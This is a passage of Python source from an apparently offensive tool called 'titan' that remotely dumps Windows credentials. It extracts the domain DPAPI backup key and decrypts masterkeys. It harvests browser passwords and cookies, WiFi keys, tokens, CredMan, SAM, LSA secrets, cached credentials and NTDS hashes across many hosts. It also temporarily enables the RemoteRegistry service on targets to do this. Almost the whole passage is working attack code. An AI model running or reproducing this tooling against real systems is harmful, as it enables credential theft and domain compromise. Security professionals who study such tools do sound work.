        key_enc   = _lsad.hLsarRetrievePrivateData(dce, policy, f'G$BCKUPKEY_{guid}')
        key_plain = _impcrypto.decryptSecret(session_key, key_enc)

        _lsad.hLsarClose(dce, policy)
        dce.disconnect()

        pbk = _PBKEY(key_plain)
        buf = bytes(pbk['Data'])[:pbk['KeyLength']]

        bitlen = struct.unpack_from('<I', buf, 12)[0]
        pubexp = struct.unpack_from('<I', buf, 16)[0]
        n, h   = bitlen // 8, bitlen // 16
        off    = 20

        def _lei(b, o, s): return int.from_bytes(b[o:o+s], 'little')

        modulus     = _lei(buf, off, n);  off += n
        prime1      = _lei(buf, off, h);  off += h
        prime2      = _lei(buf, off, h);  off += h
        exp1        = _lei(buf, off, h);  off += h
        exp2        = _lei(buf, off, h);  off += h
        coefficient = _lei(buf, off, h);  off += h
        privexp     = _lei(buf, off, n)

        pub  = RSAPublicNumbers(pubexp, modulus)
        priv = RSAPrivateNumbers(prime1, prime2, privexp, exp1, exp2, coefficient, pub)
        rsa_key = priv.private_key(default_backend())
        pem = rsa_key.private_bytes(Encoding.PEM, PrivateFormat.TraditionalOpenSSL, NoEncryption())

        out_path = getattr(args, 'backupkey_out', None) or \
                   os.path.join(args.output_dir or '.', f'{host}_dpapi_bk.pem')
        with open(out_path, 'wb') as fh:
            fh.write(pem)

        out.append(f'[+] RSA {bitlen}-bit domain backup key saved → {out_path}')
        out.append(f'    Use: titan dump --dpapi --dpapi-backupkey {out_path} -t <target>')

    except Exception as e:
        out.append(f'[!] Backup key extraction failed: {e}')


# ── DPAPI: helpers ────────────────────────────────────────────────────────────

def _fetch_dpapi_system(host: str, auth: list, verbose: bool) -> str:
    raw = _reg_read('dumplsasecrets', auth, host, ['-ConsoleOutputStyle', 'Csv'], verbose)
    for row in csv.DictReader(io.StringIO(raw)):
        if row.get('Name', '').strip() == 'DPAPI_SYSTEM':
            return (row.get('CurrentValueHex', '') or '').strip()
    return None


def _fetch_sam_nt_hashes(host: str, auth: list, verbose: bool) -> dict:
    """Re-fetch SAM hashes for DPAPI masterkey decrypt when not already available."""
    sk_raw = _reg_read('syskey', auth, host, [], verbose=verbose)
    syskey = _syskey_from_output(sk_raw)
    if syskey == '(not retrieved)':
        return {}
    out_lines = []
    hashes = _dump_sam(host, auth, syskey, out_lines, verbose=verbose)
    return hashes


# ── DPAPI: orchestration ──────────────────────────────────────────────────────

def _dump_dpapi(host: str, args, auth: list, dpapi_system_hex: str,
                sam_hashes: dict, out: list, verbose: bool = False):
    """Full DPAPI credential dump."""
    if not SMB_BIN or not os.path.exists(SMB_BIN):
        out.append('\n[!] Smb2Client binary not found — skipping DPAPI dump')
        return

    out.append(f'\n[*] DPAPI Credential Dump ({host})')
    out.append('=' * 60)

    if not dpapi_system_hex:
        dpapi_system_hex = _fetch_dpapi_system(host, auth, verbose)

    machine_key = None
    user_key    = None
    if dpapi_system_hex and len(dpapi_system_hex) >= 88:
        blob = bytes.fromhex(dpapi_system_hex)
        machine_key = blob[4:24]
        user_key    = blob[24:44]
        out.append(f'[*] DPAPI_SYSTEM machine key : {machine_key.hex()}')
        out.append(f'[*] DPAPI_SYSTEM user key    : {user_key.hex()}')

    bk_pem  = None
    bk_path = getattr(args, 'dpapi_backupkey', None)
    if bk_path:
        try:
            with open(bk_path, 'rb') as f:
                bk_pem = f.read()
            out.append(f'[*] Domain backup key loaded: {bk_path}')
        except Exception as e:
            out.append(f'[!] Could not load backup key {bk_path}: {e}')

    print(f'[*] Collecting DPAPI files for {host} — grab a coffee, this takes a moment...',
          file=sys.stderr, flush=True)
    out.append(f'[*] Collecting DPAPI files for {host} — grab a coffee...')
    workdir = tempfile.mkdtemp(prefix='titan_dpapi_')

    try:
        files = _collect_dpapi_files(host, auth, workdir, verbose)

        n_sys  = len(files['sys_mks_root']) + len(files['sys_mks_user'])
        n_user = sum(len(v) for v in files['user_mks'].values())
        n_cred = sum(len(v) for v in files['credman'].values())

        if n_sys == 0 and n_user == 0 and n_cred == 0:
            probe, probe_rc = _smb('ls', auth,
                                   [rf'\\{host}\C$\Windows\System32',
                                    '-Depth', '0', '-ConsoleOutputStyle', 'Json'],
                                   False, 20)
            if probe_rc != 0 or 'LOGON_FAILURE' in probe or 'ACCESS_DENIED' in probe:
                out.append('[!] Authentication failed or access denied — verify credentials')

        out.append(f'[*] Found: {n_sys} system MK, {n_user} user MK, '
                   f'{n_cred} credman blob(s), '
                   f'{len(files["chrome"])} Chrome / {len(files["edge"])} Edge / '
                   f'{len(files["brave"])} Brave profile(s), '
                   f'{len(files["wifi_profiles"])} WiFi profile(s), '
                   f'{len(files["wam_tokens"])} WAM token cache(s), '
                   f'{len(files["rdcman"])} RDCMan config(s)')

        masterkeys = {}

        def _try_mk(mkf_path, key, label_key):
            data = open(mkf_path, 'rb').read()
            guid, mk = _mk_decrypt_file(data, key)
            if guid and mk:
                masterkeys[guid] = mk
                return True
            return False

        if machine_key and files['sys_mks_root'] and not getattr(args, 'dpapi_no_system', False):
            dec = sum(_try_mk(p, machine_key, 'machine') for p in files['sys_mks_root'])
            out.append(f'[*] System root MKs decrypted: {dec}/{len(files["sys_mks_root"])}')

        if user_key and files['sys_mks_user'] and not getattr(args, 'dpapi_no_system', False):
            dec = sum(_try_mk(p, user_key, 'user') for p in files['sys_mks_user'])
            out.append(f'[*] System\\User MKs decrypted: {dec}/{len(files["sys_mks_user"])}')

        if bk_pem and files['user_mks']:
            decrypted = 0
            for username, mkfs in files['user_mks'].items():
                for mkf_path in mkfs:
                    try:
                        data = open(mkf_path, 'rb').read()
                        from impacket.dpapi import MasterKeyFile as _MKF2
                        mkf_obj = _MKF2(data)
                        mk_len  = mkf_obj['DomainKeyLen']
                        if mk_len == 0:
                            continue
                        from impacket.dpapi import DomainKey as _DK
                        from cryptography.hazmat.primitives.serialization import (
                            load_pem_private_key, load_der_private_key)
                        from cryptography.hazmat.primitives.asymmetric.padding import PKCS1v15
                        offset = (len(mkf_obj) + mkf_obj['MasterKeyLen'] +
                                  mkf_obj['BackupKeyLen'] + mkf_obj['CredHistLen'])
                        dk_data = data[offset:offset + mk_len]
                        dk = _DK(dk_data)
                        try:
                            privkey = load_pem_private_key(bk_pem, password=None,
                                                           backend=default_backend())
                        except Exception:
                            privkey = load_der_private_key(bk_pem, password=None,
                                                           backend=default_backend())
                        enc   = bytes(reversed(dk['SecretData']))
                        plain = privkey.decrypt(enc, PKCS1v15())
                        if plain and len(plain) >= 8:
                            mk_sz = struct.unpack_from('<I', plain, 0)[0]
                            if 8 + mk_sz <= len(plain):
                                mk_bytes  = plain[8:8 + mk_sz]
                                guid_raw  = data[12:84]
                                guid      = guid_raw.decode('utf-16-le').rstrip('\x00').lower()
                                masterkeys[guid] = mk_bytes
                                decrypted += 1
                    except Exception:
                        pass
            if decrypted:
                out.append(f'[*] User MKs via backup key: {decrypted}')

        if files['user_mks'] and not sam_hashes and not bk_pem:
            sam_hashes = _fetch_sam_nt_hashes(host, auth, verbose)

        if sam_hashes and files['user_mks']:
            decrypted = 0
            for username, mkfs in files['user_mks'].items():
                nt_hex = sam_hashes.get(username.lower())
                if not nt_hex or nt_hex == EMPTY_NT:
                    continue
                nt_bytes = bytes.fromhex(nt_hex)
                sid = files['user_sids'].get(username, '')
                keys = _derive_user_keys(sid, nt_bytes) if sid else [nt_bytes]
                for mkf_path in mkfs:
                    try:
                        data = open(mkf_path, 'rb').read()
                        for key in keys:
                            guid, mk = _mk_decrypt_file(data, key)
                            if guid and mk and guid not in masterkeys:
                                masterkeys[guid] = mk
                                decrypted += 1
                                break
                    except Exception:
                        pass
            if decrypted:
                out.append(f'[*] User MKs via NT hash: {decrypted}')

        password = getattr(args, 'password', None) or ''
        if password and files['user_mks']:
            decrypted = 0
            for username, mkfs in files['user_mks'].items():
                sid = files['user_sids'].get(username, '')
                if not sid:
                    continue
                keys = _derive_password_keys(sid, password)
                for mkf_path in mkfs:
                    try:
                        data = open(mkf_path, 'rb').read()
                        for key in keys:
                            guid, mk = _mk_decrypt_file(data, key)
                            if guid and mk and guid not in masterkeys:
                                masterkeys[guid] = mk
                                decrypted += 1
                                break
                    except Exception:
                        pass
            if decrypted:
                out.append(f'[*] User MKs via password: {decrypted}')

        total_mk = len(masterkeys)
        out.append(f'[*] Total masterkeys available: {total_mk}')
        if total_mk == 0:
            out.append('[!] No masterkeys decrypted — browser passwords and CredMan will be encrypted')
            out.append('    Domain accounts: titan dump --backupkey -t <DC>  →  '
                       'titan dump --dpapi --dpapi-backupkey <pem> -t <target>')
            out.append('    Local accounts:  ensure SAM was dumped first (-A or --sam --dpapi)')
        elif not any(files['user_mks'].values()):
            pass
        else:
            # Diagnose Chrome key types before dumping — helps the user understand output
            all_browsers = [
                (files['chrome'], 'Chrome'),
                (files['edge'],   'Edge'),
                (files['brave'],  'Brave'),
            ]
            appb_count = dpapi_count = no_mk_count = 0
            for browser_files, _ in all_browsers:
                for info in browser_files.values():
                    _, kt = _chrome_aes_key(info.get('local_state'), masterkeys)
                    if kt == 'appb':        appb_count  += 1
                    elif kt == 'dpapi':     dpapi_count += 1
                    elif kt in ('dpapi_no_mk', 'appb_no_mk'): no_mk_count += 1
            if appb_count or dpapi_count or no_mk_count:
                out.append(f'[*] Browser key types: {dpapi_count} DPAPI-decrypted, '
                           f'{appb_count} APPB-decrypted (Chrome 127+), '
                           f'{no_mk_count} encrypted (masterkey unavailable)')

        _dump_browser_passwords(files['chrome'], masterkeys, 'Chrome', out)
        _dump_browser_passwords(files['edge'],   masterkeys, 'Edge',   out)
        _dump_browser_passwords(files['brave'],  masterkeys, 'Brave',  out)
        _dump_browser_cookies(files['chrome'],   masterkeys, 'Chrome', out)
        _dump_browser_cookies(files['edge'],     masterkeys, 'Edge',   out)
        _dump_browser_cookies(files['brave'],    masterkeys, 'Brave',  out)
        _dump_wifi_profiles(files['wifi_profiles'], masterkeys, out)
        _dump_wam_tokens(files['wam_tokens'],    masterkeys, out)
        _dump_rdcman(files['rdcman'],            masterkeys, out)
        _dump_sccm_naa(host, auth, masterkeys, out, verbose)
        _dump_task_scheduler(host, auth, workdir, out, verbose)
        _dump_credman(files['credman'], masterkeys, out)

    finally:
        shutil.rmtree(workdir, ignore_errors=True)

    out.append(f'\n[*] DPAPI dump complete: {host}')


# ── Remote Registry management ────────────────────────────────────────────────

SCM_BIN = find_binary('Scm')


class _RemoteRegistry:
    """Start RemoteRegistry if stopped, restore original state on exit. Uses Scm."""

    _SVC = 'RemoteRegistry'

    def __init__(self, host, auth, verbose=False):
        self._host          = host
        self._auth          = auth
        self._verbose       = verbose
        self._should_stop   = False
        self._was_disabled  = False
        self._did_start     = False

    def _scm(self, subcmd, extra=None):
        args = [self._host, self._SVC] + (extra or [])
        cmd = [SCM_BIN, subcmd] + self._auth + args
        if self._verbose:
            print(f'  >> {" ".join(cmd)}', file=sys.stderr)
        try:
            r = subprocess.run(cmd, capture_output=True, text=True,
                               timeout=30, env=make_env())
            if self._verbose and r.stderr:
                for line in r.stderr.splitlines():
                    if line.strip():
                        print(f'  [!] {line.strip()}', file=sys.stderr)
            return r.stdout, r.returncode, r.stderr
        except Exception as e:
            return '', 1, str(e)

    def _query_state(self):
        """Returns service state string (e.g. 'Running', 'Stopped') or None."""
        out, rc = _run(SCM_BIN, 'query', self._auth,
                       [self._host, '-States', 'All',
                        '-ConsoleOutputStyle', 'Csv', '-OutputHeaders'],
                       verbose=self._verbose)
        if not out.strip():
            return None
        for row in csv.DictReader(io.StringIO(out)):
            svc = (row.get('ServiceName') or '').strip()
            if svc == self._SVC:
                return (row.get('State') or '').strip()
        return None

    def __enter__(self):
        if self._host is None:
            return self
        try:
            import time
            state = self._query_state()
            if self._verbose:
                print(f'  [*] RemoteRegistry state: {state}', file=sys.stderr)

            if state and state.lower() in ('stopped', 'stop_pending', '1'):
                self._should_stop = True
                print(f'[*] RemoteRegistry: stopped → starting', file=sys.stderr)
                _out, _rc, _err = self._scm('start')
                if _rc != 0 and 'ERROR_SERVICE_DISABLED' in (_err or ''):
                    print(f'[*] RemoteRegistry: disabled → enabling temporarily',
                          file=sys.stderr)
                    self._scm('changeconfig', ['Demand'])
                    self._was_disabled = True
                    _out, _rc, _err = self._scm('start')

                if _rc == 0 and 'Started' in (_err or ''):
                    self._did_start = True
                    for _w in range(10):
                        time.sleep(1)
                        s = self._query_state()
                        if s and s.lower() in ('running', '4'):
                            break
                elif _rc != 0:
                    print(f'[!] RemoteRegistry: failed to start (rc={_rc})',
                          file=sys.stderr)
            elif state:
                if self._verbose:
                    print(f'[*] RemoteRegistry: already running', file=sys.stderr)
            elif self._verbose:
                print('[*] RemoteRegistry: state unknown (SCM query gave no records)', file=sys.stderr)
        except Exception as e:
            if self._verbose:
                print(f'  [!] RemoteRegistry enable failed: {e}', file=sys.stderr)
        return self

    def __exit__(self, *exc):
        try:
            if self._should_stop and self._did_start:
                print('  [*] RemoteRegistry: stopping (restoring original state)',
                      file=sys.stderr)
                self._scm('stop')
            if self._was_disabled:
                if self._verbose:
                    print('  [*] RemoteRegistry: re-disabling', file=sys.stderr)
                self._scm('changeconfig', ['Disabled'])
        except Exception as e:
            if self._verbose:
                print(f'  [!] RemoteRegistry restore failed: {e}', file=sys.stderr)


# ── Per-host orchestration ────────────────────────────────────────────────────

def _check_host(host: str, auth: list, tcp_timeout: float = 3) -> str:
    """Returns 'ok', 'unreachable', or 'auth_failed'."""
    import socket
    try:
        with socket.create_connection((host, 445), timeout=tcp_timeout):
            pass
    except (OSError, socket.timeout):
        return 'unreachable'

    smb_timeout = max(5, int(tcp_timeout * 3))
    out, rc = _smb('ls', auth,
                   [rf'\\{host}\IPC$', '-Depth', '0', '-ConsoleOutputStyle', 'Json'],
                   False, smb_timeout)
    if rc != 0:
        return 'auth_failed'
    return 'ok'


def dump_host(host, args, auth):
    """Run all requested dump operations. Returns (sections_dict, nt_hashes_list)."""
    header = [f'\n{"=" * 60}', f'TARGET: {host}', f'{"=" * 60}']
    footer = [f'\n[*] Done: {host}']

    if getattr(args, 'no_pass', False) or getattr(args, 'kerberos', False):
        import socket as _sock
        try:
            with _sock.create_connection((host, 445), timeout=getattr(args, 'timeout', 3)):
                pass
        except (OSError, _sock.timeout):
            return 'unreachable', []
    else:
        status = _check_host(host, auth, tcp_timeout=getattr(args, 'timeout', 3))
        if status != 'ok':
            return status, []

    nt_hashes        = []
    sam_hashes       = {}
    dpapi_system_hex = None

    sec_sam       = []
    sec_lsa       = []
    sec_cache     = []
    sec_dpapi     = []
    sec_ntds      = []
    sec_backupkey = []

    if args.ntds:
        _dump_ntds(host, args, auth, sec_ntds, nt_hashes, verbose=args.verbose)
    else:
        need_syskey = args.sam or args.lsa or args.cache
        _reg_auth_failed = False
        _reg_fail_why    = ''
        # Relay mode: Titanis Reg normally uses RPC-over-TCP (port 135) which ntlmrelayx SOCKS cannot relay,
        # so every read is forced over the named pipe. Otherwise the open mode is learned per host (_RegAccess).
        _force_smb = bool(getattr(args, 'no_pass', False))

        with _RemoteRegistry(host if need_syskey else None, auth,
                             verbose=args.verbose):
            if need_syskey:
                if args.verbose:
                    print(f'[*] {host}: syskey', file=sys.stderr)
                syskey_val = _syskey_from_output(
                    _reg_read('syskey', auth, host, [], verbose=args.verbose, force_smb=_force_smb))
                if syskey_val == '(not retrieved)':
                    _reg_auth_failed = True
                    _reg_fail_why    = _reg_access(host).last_error
                else:
                    syskey_line = f'[*] SYSKEY: {syskey_val}'
                    if args.sam:   sec_sam.append(syskey_line)
                    if args.lsa:   sec_lsa.append(syskey_line)
                    if args.cache: sec_cache.append(syskey_line)

            if not _reg_auth_failed:
                if args.sam:
                    if args.verbose:
                        print(f'[*] {host}: SAM hashes', file=sys.stderr)
                    sam_hashes = _dump_sam(host, auth, syskey_val, sec_sam, verbose=args.verbose)

                nlkm_hex = None
                if args.lsa:
                    if args.verbose:
                        print(f'[*] {host}: LSA secrets', file=sys.stderr)
                    lsa_raw = _reg_read('dumplsasecrets', auth, host,
                                        ['-ConsoleOutputStyle', 'Csv'], verbose=args.verbose)
                    nlkm_hex, dpapi_system_hex = _dump_lsa(host, lsa_raw, auth, sec_lsa,
                                                            verbose=args.verbose)

                if args.cache:
                    if args.verbose:
                        print(f'[*] {host}: credential cache', file=sys.stderr)
                    cache_raw = _reg_read('list', auth, host,
                                          [r'HKLM\SECURITY\Cache',
                                           '-IncludeData', '-ConsoleOutputStyle', 'Csv'],
                                          verbose=args.verbose)
                    _dump_cache(host, cache_raw, nlkm_hex, sec_cache)

        if _reg_auth_failed:
            why = _reg_fail_why or 'Reg returned no output'
            if 'ACCESS_DENIED' in why:
                msg = (f'[!] {host} — registry read refused: {why}\n'
                       f'    Tried TCP and named pipe, backup-restore and plain opens: the registry session carried no admin\n'
                       f'    token on any of them. If the account is in the local Administrators group and another registry\n'
                       f'    tool works, run with -v and compare the open it uses; otherwise the account is not admin here.')
                status = 'registry read refused (no admin token on the registry session)'
            else:
                hint = ('    Kerberos: the system Kerberos library could not use the ticket for this server - /etc/krb5.conf\n'
                        '    needs the realm: [libdefaults] default_realm, [realms] <REALM> = { kdc = <dc-ip> },\n'
                        '    [domain_realm] .<domain> = <REALM>\n') if 'No credential is available' in why else (
                       f'    Kerberos: ccache must have a cifs/ SPN — getST.py -spn cifs/{host} ...\n')
                msg = (f'[!] {host} — syskey not retrieved: {why}\n'
                       + hint +
                       f'    Password/hash: verify credentials and network access (RPC 135 + dynamic ports, or 445)')
                status = 'syskey not retrieved'
            print(msg, file=sys.stderr)
            return status, []

    if getattr(args, 'dpapi', False):
        _dump_dpapi(host, args, auth, dpapi_system_hex, sam_hashes, sec_dpapi,
                    verbose=args.verbose)

    if getattr(args, 'backupkey', False):
        _dump_backupkey(host, args, auth, sec_backupkey)

    def _build(lines):
        if not lines:
            return ''
        return '\n'.join(header + lines + footer)

    all_lines = sec_ntds or (sec_sam + sec_lsa + sec_cache + sec_dpapi + sec_backupkey)
    sections = {
        'sam':       _build(sec_sam),
        'lsa':       _build(sec_lsa),
        'cache':     _build(sec_cache),
        'dpapi':     _build(sec_dpapi),
        'ntds':      _build(sec_ntds),
        'backupkey': _build(sec_backupkey),
        'all':       _build(all_lines),
    }
    return sections, nt_hashes


# ── Entry point ───────────────────────────────────────────────────────────────

def _process_host(host, args, auth, print_lock):
    with print_lock:
        print(f'[*] Processing {host} ...', file=sys.stderr, flush=True)

    result, nt_hashes = dump_host(host, args, auth)

    if isinstance(result, str):
        msgs = {'unreachable': f'[-] {host} — unreachable',
                'auth_failed': f'[-] {host} — authentication failed'}
        with print_lock:
            print(msgs.get(result, f'[-] {host} — {result}'), file=sys.stderr, flush=True)
        return

    sections = result
    safe = re.sub(r'[\\/:*?"<>|]', '_', host)

    if args.output_dir:
        section_map = {
            'sam':       f'{safe}_dump_sam.txt',
            'lsa':       f'{safe}_dump_lsa.txt',
            'cache':     f'{safe}_dump_cache.txt',
            'dpapi':     f'{safe}_dump_dpapi.txt',
            'ntds':      f'{safe}_dump_ntds.txt',
            'backupkey': f'{safe}_dump_backupkey.txt',
        }
        for key, fname in section_map.items():
            content = sections.get(key, '')
            if not content:
                continue
            path = os.path.join(args.output_dir, fname)
            with open(path, 'w') as fh:
                fh.write(content + '\n')
            with print_lock:
                print(f'[*] Saved → {path}', file=sys.stderr, flush=True)

        if nt_hashes:
            hp = os.path.join(args.output_dir, f'{safe}_dump_ntds_hashes.txt')
            with open(hp, 'w') as fh:
                fh.write('\n'.join(nt_hashes) + '\n')
            with print_lock:
                print(f'[*] Saved → {hp}  (NT hashes — hashcat -m 1000)',
                      file=sys.stderr, flush=True)

        written_sections = [k for k in section_map if sections.get(k)]
        if len(written_sections) > 1:
            all_content = sections.get('all', '')
            if all_content:
                all_path = os.path.join(args.output_dir, f'{safe}_dump_all.txt')
                with open(all_path, 'w') as fh:
                    fh.write(all_content + '\n')
                with print_lock:
                    print(f'[*] Saved → {all_path}', file=sys.stderr, flush=True)
    else:
        with print_lock:
            print(sections.get('all', ''), flush=True)


def _expand_hosts(raw):
    """Expand host strings — IPs, hostnames, CIDR ranges, dash ranges."""
    import ipaddress
    out = []
    for entry in raw:
        entry = entry.strip()
        if not entry or entry.startswith('#'):
            continue
        if '/' in entry:
            try:
                for ip in ipaddress.ip_network(entry, strict=False).hosts():
                    out.append(str(ip))
                continue
            except ValueError:
                pass
        if re.match(r'^\d+\.\d+\.\d+\.\d+-\d+$', entry):
            base, end = entry.rsplit('-', 1)
            parts = base.split('.')
            try:
                for i in range(int(parts[3]), int(end) + 1):
                    out.append(f'{parts[0]}.{parts[1]}.{parts[2]}.{i}')
                continue
            except (ValueError, IndexError):
                pass
        out.append(entry)
    return out


def main():
    args  = parse_args()
    auth  = auth_args(args)

    if args.target and os.path.isfile(args.target):
        print(f'[!] -t/--target expects a hostname, not a file.  Use -f/--file {args.target!r}',
              file=sys.stderr)
        sys.exit(1)

    raw   = ([args.target] if args.target else [h.strip() for h in args.file])
    hosts = _expand_hosts(raw)

    if args.output_dir:
        os.makedirs(args.output_dir, exist_ok=True)

    threads    = max(1, getattr(args, 'threads', 1))
    print_lock = __import__('threading').Lock()

    if threads == 1 or len(hosts) == 1:
        for host in hosts:
            _process_host(host, args, auth, print_lock)
    else:
        from concurrent.futures import ThreadPoolExecutor, as_completed
        if not args.output_dir:
            print('[!] -j/--threads requires -o/--output (results would be interleaved)',
                  file=sys.stderr)
            sys.exit(1)
        with ThreadPoolExecutor(max_workers=threads) as pool:
            futs = {pool.submit(_process_host, h, args, auth, print_lock): h
                    for h in hosts}
            for fut in as_completed(futs):
                try:
                    fut.result()
                except Exception as e:
                    with print_lock:
                        print(f'[!] {futs[fut]}: {e}', file=sys.stderr, flush=True)


if __name__ == '__main__':
    main()
